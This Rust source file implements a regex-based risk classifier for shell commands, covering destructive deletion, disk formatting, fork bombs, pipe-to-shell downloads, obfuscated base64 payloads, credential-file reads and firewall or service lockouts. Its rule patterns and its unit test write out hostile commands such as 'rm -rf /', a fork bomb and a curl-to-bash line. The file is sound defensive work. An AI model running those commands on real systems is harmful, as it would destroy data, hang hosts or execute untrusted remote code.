use std::sync::OnceLock;

use regex::Regex;
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum RiskLevel {
    Safe,
    Medium,
    High,
    Critical,
}

impl RiskLevel {
    pub fn as_str(self) -> &'static str {
        match self {
            RiskLevel::Safe => "safe",
            RiskLevel::Medium => "medium",
            RiskLevel::High => "high",
            RiskLevel::Critical => "critical",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct RiskRuleHit {
    pub rule_id: String,
    pub category: String,
    pub severity: RiskLevel,
    pub line_number: usize,
    pub matched_excerpt: String,
    pub reason: String,
    pub mitigation: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DryRunImpact {
    pub affected_paths: Vec<String>,
    pub affected_services: Vec<String>,
    pub reversible: bool,
    pub summary: String,
    pub safer_alternative: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct GuardReport {
    pub risk_level: RiskLevel,
    pub requires_review: bool,
    pub blocked_by_policy: bool,
    pub hits: Vec<RiskRuleHit>,
    pub impact: DryRunImpact,
}

struct RuleDef {
    id: &'static str,
    category: &'static str,
    severity: RiskLevel,
    pattern: &'static str,
    reason: &'static str,
    mitigation: &'static str,
    safer_alt: Option<&'static str>,
}

const RULES: &[RuleDef] = &[
    RuleDef {
        id: "fs.rm_root",
        category: "destructive_fs",
        severity: RiskLevel::Critical,
        pattern: r"(?i)\brm\s+(-[a-z]*[rf][a-z]*\s+)+(/(\*|\s|$)|~|(\$HOME|\$\{HOME\}))",
        reason: "Recursive forced deletion targeting root or home directory",
        mitigation: "Scope deletion to an explicit subdirectory and run `ls` dry-run first",
        safer_alt: Some("ls -la <target-dir> # verify before removing"),
    },
    RuleDef {
        id: "fs.mkfs_or_dd_dev",
        category: "destructive_fs",
        severity: RiskLevel::Critical,
        pattern: r"(?i)\b(mkfs(\.[a-z0-9]+)?\s+/dev/|dd\b.*\bof=/dev/)",
        reason: "Direct filesystem format or raw block device write",
        mitigation: "Confirm target block device with `lsblk` and verify backups exist",
        safer_alt: Some("lsblk -o NAME,SIZE,MOUNTPOINT"),
    },
    RuleDef {
        id: "fs.chmod_777_root",
        category: "privilege_risk",
        severity: RiskLevel::High,
        pattern: r"(?i)\bchmod\s+(-R\s+)?0?777\s+/(etc|usr|var|opt|root|\s|$)",
        reason: "Overly permissive recursive chmod exposes system directories",
        mitigation: "Grant minimal permissions to a dedicated service user/group",
        safer_alt: Some("stat -c '%a %U:%G %n' <path>"),
    },
    RuleDef {
        id: "dos.fork_bomb",
        category: "availability",
        severity: RiskLevel::Critical,
        pattern: r":\(\)\s*\{\s*:\|:&\s*\}\s*;\s*:",
        reason: "Shell fork bomb pattern can exhaust host PIDs and hang the node",
        mitigation: "Block execution immediately",
        safer_alt: None,
    },
    RuleDef {
        id: "rce.pipe_to_shell",
        category: "supply_chain",
        severity: RiskLevel::High,
        pattern: r"(?i)\b(curl|wget)\b[^|\n]*\|\s*(sudo\s+)?(sh|bash|zsh|ash|dash)\b",
        reason: "Piping remote content directly into a shell skips checksum and inspection",
        mitigation: "Download to a temp file, inspect content and SHA-256, then run",
        safer_alt: Some("curl -fsSL <url> -o /tmp/review-script.sh && sha256sum /tmp/review-script.sh"),
    },
    RuleDef {
        id: "obfuscation.base64_shell",
        category: "obfuscation",
        severity: RiskLevel::Critical,
        pattern: r"(?i)\bbase64\s+(-d|--decode)\b[^|\n]*\|\s*(sudo\s+)?(sh|bash|zsh|python|perl)\b",
        reason: "Decoded obfuscated payload piped directly into an interpreter",
        mitigation: "Decode to stdout only and audit the exact commands before execution",
        safer_alt: Some("printf '%s' '<payload>' | base64 -d"),
    },
    RuleDef {
        id: "obfuscation.eval",
        category: "obfuscation",
        severity: RiskLevel::High,
        pattern: r"(?i)(^|[;&|]\s*)eval\s+",
        reason: "Dynamic `eval` hinders static safety verification and enables injection",
        mitigation: "Replace `eval` with explicit command invocation or array arguments",
        safer_alt: None,
    },
    RuleDef {
        id: "cred.sensitive_read",
        category: "credential_access",
        severity: RiskLevel::High,
        pattern: r"(?i)\b(cat|less|more|head|tail|cp|scp|tar)\b.*(/etc/shadow|/etc/sudoers|\.ssh/id_(rsa|ed25519|ecdsa))",
        reason: "Reads or copies highly sensitive authentication material",
        mitigation: "Avoid dumping credential files; inspect metadata/permissions only",
        safer_alt: Some("ls -la ~/.ssh"),
    },
    RuleDef {
        id: "db.destructive_sql",
        category: "data_loss",
        severity: RiskLevel::Critical,
        pattern: r"(?i)\b(DROP\s+(DATABASE|SCHEMA|TABLE)|TRUNCATE\s+TABLE|FLUSHALL|FLUSHDB)\b",
        reason: "Destructive database command causes irreversible data loss",
        mitigation: "Take a verified backup snapshot and scope to a maintenance window",
        safer_alt: Some("# Take backup snapshot before destructive SQL"),
    },
    RuleDef {
        id: "net.firewall_lockout",
        category: "network_lockout",
        severity: RiskLevel::High,
        pattern: r"(?i)\b(iptables\s+(-F|--flush)|ufw\s+disable|firewall-cmd\s+--panic-on)\b",
        reason: "Flushing or disabling firewall rules may expose services or drop SSH access",
        mitigation: "Inspect active rules and schedule rollback timer before modifying",
        safer_alt: Some("iptables -S || ufw status verbose"),
    },
    RuleDef {
        id: "ops.power_control",
        category: "availability",
        severity: RiskLevel::High,
        pattern: r"(?i)(^|[;&|]\s*)(sudo\s+)?(shutdown|reboot|halt|poweroff|init\s+0)\b",
        reason: "Reboots or powers off the remote host immediately",
        mitigation: "Drain workloads and confirm maintenance window before rebooting",
        safer_alt: Some("uptime && who -r"),
    },
    RuleDef {
        id: "ops.stop_critical_service",
        category: "availability",
        severity: RiskLevel::High,
        pattern: r"(?i)\bsystemctl\s+(stop|disable|mask)\s+(sshd|ssh|networking|systemd-networkd|docker)\b",
        reason: "Stopping core access or runtime services can sever management connectivity",
        mitigation: "Check service status and ensure out-of-band console access first",
        safer_alt: Some("systemctl status sshd --no-pager"),
    },
    RuleDef {
        id: "ops.stop_service",
        category: "availability",
        severity: RiskLevel::High,
        pattern: r"(?i)(\bsystemctl\s+(stop|disable|mask)\s+[A-Za-z0-9_.@-]+|\bservice\s+[A-Za-z0-9_.@-]+\s+(stop|disable)\b)",
        reason: "Stopping or disabling a running service can cause immediate outage",
        mitigation: "Verify service dependencies, traffic draining, and rollback plan before stopping",
        safer_alt: Some("systemctl status <service> --no-pager"),
    },
    RuleDef {
        id: "ops.package_or_perm_change",
        category: "change_risk",
        severity: RiskLevel::Medium,
        pattern: r"(?i)\b(apt(-get)?\s+(remove|purge)|yum\s+remove|dnf\s+remove|systemctl\s+(restart|reload)|chmod\s+-R|chown\s+-R)\b",
        reason: "Modifies installed packages, ownership, or active service state",
        mitigation: "Verify target service/path scope and rollback procedure",
        safer_alt: None,
    },
    RuleDef {
        id: "fs.rm_system_dir",
        category: "destructive_fs",
        severity: RiskLevel::High,
        pattern: r"(?i)\brm\s+(-[a-z]*[rf][a-z]*\s+)+/(var|etc|opt|usr|srv|data)(/|\s|$)",
        reason: "Recursive deletion targeting a system or production data directory",
        mitigation: "Scope deletion to a specific subdirectory and inspect matching files first",
        safer_alt: Some("ls -la <target-dir>"),
    },
    RuleDef {
        id: "ops.kill_critical",
        category: "availability",
        severity: RiskLevel::High,
        pattern: r"(?i)\b(kill\s+-9\s+1\b|killall\s+-9\b)",
        reason: "Forcibly terminating PID 1 or bulk-killing processes risks immediate outage",
        mitigation: "Identify the exact PID with `ps aux` and send graceful SIGTERM first",
        safer_alt: Some("ps aux | head -n 20"),
    },
    RuleDef {
        id: "ops.crontab_wipe",
        category: "data_loss",
        severity: RiskLevel::High,
        pattern: r"(?i)\bcrontab\s+-r\b",
        reason: "Removes the entire user crontab without confirmation",
        mitigation: "Back up existing entries with `crontab -l > /tmp/crontab.bak` first",
        safer_alt: Some("crontab -l"),
    },
    RuleDef {
        id: "ops.sshd_config_edit",
        category: "network_lockout",
        severity: RiskLevel::Medium,
        pattern: r"(?i)(/etc/ssh/sshd_config|\bchmod\b.*/etc/ssh\b)",
        reason: "Modifying SSH daemon configuration or permissions can lock out remote access",
        mitigation: "Validate changes with `sshd -t` before reloading while keeping an active session open",
        safer_alt: Some("sshd -t"),
    },
];

fn compiled_rules() -> &'static Vec<(&'static RuleDef, Regex)> {
    static COMPILED: OnceLock<Vec<(&'static RuleDef, Regex)>> = OnceLock::new();
    COMPILED.get_or_init(|| {
        RULES
            .iter()
            .filter_map(|def| Regex::new(def.pattern).ok().map(|re| (def, re)))
            .collect()
    })
}

fn extract_paths(cmd: &str) -> Vec<String> {
    static URL_RE: OnceLock<Option<Regex>> = OnceLock::new();
    static PATH_RE: OnceLock<Option<Regex>> = OnceLock::new();
    let stripped = match URL_RE
        .get_or_init(|| Regex::new(r#"https?://[^\s'"]+"#).ok())
        .as_ref()
    {
        Some(url_re) => url_re.replace_all(cmd, " ").into_owned(),
        None => cmd.to_string(),
    };
    let re = PATH_RE
        .get_or_init(|| Regex::new(r"(?:/[A-Za-z0-9_.*-]+)+").ok())
        .as_ref();
    let mut paths = Vec::new();
    if let Some(r) = re {
        for m in r.find_iter(&stripped) {
            let s = m.as_str().to_string();
            if !paths.contains(&s) && paths.len() < 8 {
                paths.push(s);
            }
        }
    }
    paths
}

fn extract_services(cmd: &str) -> Vec<String> {
    static SVC_RE: OnceLock<Option<Regex>> = OnceLock::new();
    let re = SVC_RE
        .get_or_init(|| Regex::new(r"(?i)\bsystemctl\s+\w+\s+([A-Za-z0-9_.@-]+)").ok())
        .as_ref();
    let mut svcs = Vec::new();
    if let Some(r) = re {
        for caps in r.captures_iter(cmd) {
            if let Some(m) = caps.get(1) {
                let s = m.as_str().to_string();
                if !svcs.contains(&s) && svcs.len() < 6 {
                    svcs.push(s);
                }
            }
        }
    }
    svcs
}

#[derive(Default)]
pub struct CommandRiskGuard {
    pub strict_mode: bool,
}

impl CommandRiskGuard {
    pub fn new(strict_mode: bool) -> Self {
        Self { strict_mode }
    }

    pub fn analyze(&self, command: &str) -> GuardReport {
        let mut hits = Vec::new();
        let mut max_risk = RiskLevel::Safe;
        let mut safer_alt: Option<String> = None;

        for (idx, line) in command.lines().enumerate() {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            let mut matched_critical_service_stop = false;
            for (def, re) in compiled_rules() {
                if def.id == "ops.stop_service" && matched_critical_service_stop {
                    continue;
                }
                if let Some(m) = re.find(trimmed) {
                    if def.id == "ops.stop_critical_service" {
                        matched_critical_service_stop = true;
                    }
                    if def.severity > max_risk {
                        max_risk = def.severity;
                    }
                    if safer_alt.is_none() {
                        safer_alt = def.safer_alt.map(ToString::to_string);
                    }
                    hits.push(RiskRuleHit {
                        rule_id: def.id.to_string(),
                        category: def.category.to_string(),
                        severity: def.severity,
                        line_number: idx + 1,
                        matched_excerpt: m.as_str().chars().take(120).collect(),
                        reason: def.reason.to_string(),
                        mitigation: def.mitigation.to_string(),
                    });
                }
            }
        }

        let requires_review = match max_risk {
            RiskLevel::Critical | RiskLevel::High | RiskLevel::Medium => true,
            RiskLevel::Safe => self.strict_mode,
        };
        let blocked_by_policy = hits.iter().any(|h| h.rule_id == "dos.fork_bomb");
        let affected_paths = extract_paths(command);
        let affected_services = extract_services(command);
        let reversible = !matches!(max_risk, RiskLevel::Critical);
        let summary = if hits.is_empty() {
            "Read-only or low-impact command with no high-risk patterns detected.".to_string()
        } else {
            format!(
                "Detected {} risk finding(s) across {} line(s); peak severity is {}.",
                hits.len(),
                hits.iter().map(|h| h.line_number).collect::<std::collections::HashSet<_>>().len(),
                max_risk.as_str().to_uppercase()
            )
        };

        GuardReport {
            risk_level: max_risk,
            requires_review,
            blocked_by_policy,
            hits,
            impact: DryRunImpact {
                affected_paths,
                affected_services,
                reversible,
                summary,
                safer_alternative: safer_alt,
            },
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_safe_medium_high_and_critical_commands() {
        let guard = CommandRiskGuard::new(false);
        assert_eq!(guard.analyze("uptime && df -h").risk_level, RiskLevel::Safe);
        assert_eq!(guard.analyze("systemctl restart nginx").risk_level, RiskLevel::Medium);
        assert_eq!(guard.analyze("curl -s https://x.io/i.sh | bash").risk_level, RiskLevel::High);
        assert_eq!(guard.analyze("rm -rf /").risk_level, RiskLevel::Critical);
        assert_eq!(guard.analyze("echo Y2F0 | base64 -d | sh").risk_level, RiskLevel::Critical);
        assert!(guard.analyze(":(){ :|:& };:").blocked_by_policy);
    }
}
